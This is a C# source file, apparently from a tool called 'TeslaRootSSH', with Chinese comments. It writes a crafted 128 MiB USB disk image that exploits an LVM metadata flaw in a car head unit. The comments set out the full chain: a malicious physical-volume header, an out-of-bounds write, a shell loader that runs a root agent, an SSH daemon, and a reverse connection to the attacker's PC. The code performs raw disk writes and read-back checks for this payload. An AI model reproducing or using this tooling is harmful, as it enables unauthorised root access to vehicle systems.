using System;
using System.IO;
using System.Runtime.InteropServices;

namespace TeslaRootSSH;

// 300.12（AMD）车机的 LVM 触发链：整盘写 128 MiB 镜像（B_66030 恶意 PV 元数据 + LBA 131072 root 代理）。
//
// 与 UsbDisk（200.x 的 REMOVE_CMD 末扇区只写 512 字节）不同：这里是「整盘写、会清空 U 盘」。
// 镜像由 scripts/lvm_usb.py --build --ips "<PC IP>" 生成（含 REV_HOSTS）。
// 车机侧链路：udev → lvm pvscan → LBA0 的 /bin/sh 加载器 → dd skip=131072 count=16 | /bin/sh
//   → 装 sshd:2222 + revwatch 反连 PC:2222 → 隧道映射本机 2200。
public static class LvmDisk
{
    public const long ImageSize = 128L * 1024 * 1024;
    public const int BlobBytes = 10752;          // LBA 0..20
    public const int AgentLba = 131072;          // 64 MiB 处
    public const int AgentBytes = 8192;          // 16 扇区

    // 镜像的默认落盘位置（与 lvm_usb.py 的 appdata_dir() 一致）
    public static string ImagePath =>
        Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                     "TeslaRootSSH", "lvm_B_66030_usb.img");

    public static UsbDisk.OpResult Inspect(int index)
    {
        var r = new UsbDisk.OpResult();
        var h = UsbDisk.CreateFileW(UsbDisk.Dev(index), UsbDisk.GENERIC_READ,
                                    UsbDisk.FILE_SHARE_READ | UsbDisk.FILE_SHARE_WRITE,
                                    IntPtr.Zero, UsbDisk.OPEN_EXISTING, 0, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Win32 = Marshal.GetLastWin32Error(); r.Msg = "打不开磁盘：" + UsbDisk.Win32Text(r.Win32); return r; }
        try
        {
            long len = UsbDisk.DiskLength(h);
            if (len <= 0) { r.Msg = "读不到磁盘大小"; return r; }
            r.DiskLength = len; r.BytesPerSector = UsbDisk.QueryBytesPerSector(h);
            if (len < ImageSize)
            {
                r.Ok = true; r.Msg = $"U 盘只有 {len / 1024 / 1024} MiB（< 128 MiB），不是 LVM 触发盘";
                return r;
            }
            var blob = new byte[BlobBytes];
            if (!UsbDisk.ReadAt(h, 0, BlobBytes, blob, out int e))
            { r.Win32 = e; r.Msg = "回读 LBA0 失败：" + UsbDisk.Win32Text(e); return r; }
            var agent = new byte[AgentBytes];
            if (!UsbDisk.ReadAt(h, (long)AgentLba * 512, AgentBytes, agent, out int e2))
            { r.Win32 = e2; r.Msg = "回读 LBA 131072 失败：" + UsbDisk.Win32Text(e2); return r; }

            // LBA0 是 /bin/sh 加载器（"#!/bin/sh"）；LBA 131329 那 1 字节标记由加载器的
            // `printf L | dd of=$D bs=512 seek=131329` 写入（0x4C='L' 表示加载器跑过）。
            string head = System.Text.Encoding.ASCII.GetString(blob, 0, 16);
            bool isLvm = head.StartsWith("#!/bin/sh");
            string ag = System.Text.Encoding.ASCII.GetString(agent, 0, 9);
            // 裸盘读写必须扇区对齐：整扇区读 512 字节再看首字节（读 1 字节会 ERROR_INVALID_PARAMETER）
            var msec = new byte[512];
            bool gotMark = UsbDisk.ReadAt(h, 131329L * 512, 512, msec, out _);
            string marker = !gotMark ? ""
                : (msec[0] == 0x4C ? "（加载器已运行过：LBA 131329 标记=0x4C → 越界写命中过 cmd->filter）"
                                   : $"（车机没跑过这个盘：LBA 131329 标记=0x{msec[0]:X2}，不是 0x4C → 芯片/pe 不匹配或 udev 没起 pvscan，见 esp32/README.md）");
            r.Ok = true;
            r.Msg = (isLvm ? "LBA0 是 LVM 加载器，" : "LBA0 不是 LVM 加载器，")
                  + (ag == "#!/bin/sh" ? "LBA 131072 有 root 代理。" : "LBA 131072 无代理。")
                  + marker;
            return r;
        }
        finally { UsbDisk.CloseHandle(h); }
    }

    public static UsbDisk.OpResult Write(int index, byte[] image, bool allowSystem = false)
    {
        var r = new UsbDisk.OpResult();
        if (index == 0 && !allowSystem) { r.Msg = "拒绝写磁盘 0（系统盘）。请插入 U 盘后重选。"; return r; }
        if (image.Length != ImageSize) { r.Msg = $"镜像大小 {image.Length} 字节，应为 {ImageSize}（128 MiB）"; return r; }

        var h = UsbDisk.CreateFileW(UsbDisk.Dev(index), UsbDisk.GENERIC_READ | UsbDisk.GENERIC_WRITE,
                                    UsbDisk.FILE_SHARE_READ | UsbDisk.FILE_SHARE_WRITE,
                                    IntPtr.Zero, UsbDisk.OPEN_EXISTING, UsbDisk.FILE_FLAG_WRITE_THROUGH, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Win32 = Marshal.GetLastWin32Error(); r.Msg = "打不开磁盘：" + UsbDisk.Win32Text(r.Win32); return r; }
        UsbDisk.VolLock? vl = null;
        try
        {
            long len = UsbDisk.DiskLength(h);
            if (len <= 0) { r.Msg = "读不到磁盘大小"; return r; }
            if (len < ImageSize) { r.Msg = $"U 盘只有 {len / 1024 / 1024} MiB（< 128 MiB），放不下 LVM 镜像"; return r; }
            long bs = UsbDisk.QueryBytesPerSector(h);
            r.BytesPerSector = bs; r.DiskLength = len;

            // 整盘写也必须先锁定+卸载该盘上所有卷，否则裸写被 ERROR_ACCESS_DENIED 拒掉
            vl = UsbDisk.LockVolumesOnDisk(index);
            if (vl.Handles.Count < vl.CountOnDisk || vl.Failed)
            {
                r.Win32 = 5;
                r.Msg = "写盘前无法卸载该盘上的卷：" + (vl.Err.Length > 0 ? vl.Err : "未知错误")
                        + "。请先关掉资源管理器/杀毒软件对该盘的占用，或右键「弹出」该 U 盘后重试。";
                return r;
            }

            // 分块 4 MiB 顺序写（整盘 128 MiB 一次 WriteFile 在部分 USB 桥上会短写）
            const int step = 4 * 1024 * 1024;
            for (int off = 0; off < image.Length; off += step)
            {
                int n = Math.Min(step, image.Length - off);
                var chunk = new byte[n];
                Array.Copy(image, off, chunk, 0, n);
                if (!UsbDisk.WriteAt(h, off, n, chunk, out int e))
                {
                    r.Win32 = e;
                    r.Msg = $"写扇区失败于偏移 {off}：" + UsbDisk.WriteFailText(e);
                    return r;
                }
            }
        }
        finally { UsbDisk.ReleaseVolumes(vl!); UsbDisk.CloseHandle(h); }

        // 关句柄重新打开回读校验（只验车机真读的两块：LBA 0..20 与 LBA 131072 起 8 KB）
        var hv = UsbDisk.CreateFileW(UsbDisk.Dev(index), UsbDisk.GENERIC_READ,
                                     UsbDisk.FILE_SHARE_READ | UsbDisk.FILE_SHARE_WRITE,
                                     IntPtr.Zero, UsbDisk.OPEN_EXISTING, 0, IntPtr.Zero);
        if (hv == new IntPtr(-1))
        {
            r.Win32 = Marshal.GetLastWin32Error();
            r.Msg = "写入已提交，但重新打开校验失败：" + UsbDisk.Win32Text(r.Win32);
            return r;
        }
        try
        {
            var blob = new byte[BlobBytes];
            if (!UsbDisk.ReadAt(hv, 0, BlobBytes, blob, out int e1))
            { r.Win32 = e1; r.Msg = "写入已提交，但回读 LBA0 失败：" + UsbDisk.Win32Text(e1); return r; }
            var agent = new byte[AgentBytes];
            if (!UsbDisk.ReadAt(hv, (long)AgentLba * 512, AgentBytes, agent, out int e2))
            { r.Win32 = e2; r.Msg = "写入已提交，但回读 LBA 131072 失败：" + UsbDisk.Win32Text(e2); return r; }

            for (int i = 0; i < BlobBytes; i++)
                if (blob[i] != image[i])
                { r.Msg = $"回读校验失败：LBA 0 区第 {i} 字节不一致（读 0x{blob[i]:X2}，应 0x{image[i]:X2}），换一个 U 盘重试"; return r; }
            int abase = AgentLba * 512;
            for (int i = 0; i < AgentBytes; i++)
                if (agent[i] != image[abase + i])
                { r.Msg = $"回读校验失败：LBA {AgentLba} 代理第 {i} 字节不一致（读 0x{agent[i]:X2}，应 0x{image[abase + i]:X2}），换一个 U 盘重试"; return r; }

            r.Ok = true;
            r.Msg = $"成功：整盘写入 128 MiB LVM 镜像（LBA 0 blob + LBA {AgentLba} 代理），会清空该 U 盘原有数据。";
            return r;
        }
        finally { UsbDisk.CloseHandle(hv); }
    }
}
